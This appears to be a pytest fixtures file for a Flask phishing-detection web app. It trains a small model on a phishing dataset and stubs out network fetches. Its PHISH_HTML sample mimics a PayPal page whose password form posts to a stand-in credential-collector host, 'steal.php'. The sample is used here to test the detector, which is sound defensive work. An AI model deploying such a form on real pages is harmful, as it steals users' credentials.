"""Shared fixtures. A small model is trained once per session on a sample of the
real dataset (scikit-learn backend, few epochs) so tests stay fast."""
import os
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
os.environ.setdefault("TF_CPP_MIN_LOG_LEVEL", "3")

from app import create_app  # noqa: E402
from app.extensions import db  # noqa: E402
from app.ml.dataset import load_dataframe  # noqa: E402
from app.ml.training import TrainingOptions, save_artifact, train  # noqa: E402
from app.models import ModelVersion, User  # noqa: E402
from app.models.base import utcnow  # noqa: E402
from app.utils.security import limiter  # noqa: E402

DATASET = ROOT / "data" / "raw" / "Phishing_Legitimate_full.arff"


@pytest.fixture(scope="session")
def artifact_path(tmp_path_factory):
    df = load_dataframe(DATASET).sample(1500, random_state=7)
    artifact, metrics = train(df, TrainingOptions(backend="sklearn", epochs=5, cv=2, importance_rows=100,
                                                  baselines=False))
    path = tmp_path_factory.mktemp("models") / "test.joblib"
    save_artifact(artifact, path)
    return path, metrics


@pytest.fixture()
def app(tmp_path, artifact_path):
    app = create_app("testing")
    app.config.update(MODEL_DIR=tmp_path, UPLOAD_DIR=tmp_path / "uploads", DATASET_PATH=DATASET)
    path, metrics = artifact_path
    with app.app_context():
        db.create_all()
        db.session.add(ModelVersion(version="vtest", status="ready", is_active=True, ann_backend="sklearn",
                                    artifact_path=str(path), metrics=metrics, dataset_rows=1500,
                                    finished_at=utcnow()))
        db.session.commit()
        from app.ml.registry import registry
        registry.invalidate()
        limiter.reset()
        yield app
        db.session.remove()
        db.drop_all()


@pytest.fixture()
def client(app):
    return app.test_client()


def make_user(email="user@example.com", password="secret123", role="user", name="Test User"):
    user = User(email=email, name=name, role=role)
    user.set_password(password)
    db.session.add(user)
    db.session.commit()
    return user


def login(client, email="user@example.com", password="secret123"):
    return client.post("/login", data={"email": email, "password": password}, follow_redirects=False)


@pytest.fixture()
def user(app):
    return make_user()


@pytest.fixture()
def admin(app):
    return make_user("admin@example.com", role="admin", name="Admin")


@pytest.fixture()
def auth_client(client, user):
    login(client)
    return client


@pytest.fixture()
def admin_client(client, admin):
    login(client, "admin@example.com")
    return client


PHISH_HTML = """<html><head><title></title></head><body>
<form action="http://collector.harvest-data.ru/steal.php" method="post"><input name="password"></form>
<a href="#">Sign in</a><a href="#">Help</a><a href="javascript:void(0)">x</a>
<a href="https://www.paypal.com/a">PayPal</a><a href="https://www.paypal.com/b">PayPal</a>
<img src="https://www.paypal.com/logo.png"><script src="https://www.paypal.com/x.js"></script>
<iframe src="https://evil.example/frame"></iframe><script>window.open('x')</script>
</body></html>"""

SAFE_HTML = """<html><head><title>Example Docs</title><link rel="icon" href="/favicon.ico"></head><body>
<a href="/docs">Docs</a><a href="/blog">Blog</a><a href="/about">About</a><a href="/pricing">Pricing</a>
<img src="/img/logo.png"><script src="/static/app.js"></script>
<form action="https://example.com/search"><input name="q"></form></body></html>"""


@pytest.fixture()
def fake_fetch(monkeypatch):
    """Avoid network access: every fetch returns canned HTML chosen by the URL."""
    from app.services import fetcher

    def _fetch(url, **kwargs):
        html = PHISH_HTML if ("paypal" in url or "evil" in url or "login" in url) else SAFE_HTML
        return fetcher.FetchResult(url=url, final_url=url, html=html, status=200, content_type="text/html")

    for target in ("app.services.scanner.fetch", "app.services.adversarial.fetch", "app.routes.admin.fetch"):
        monkeypatch.setattr(target, _fetch)
    return _fetch
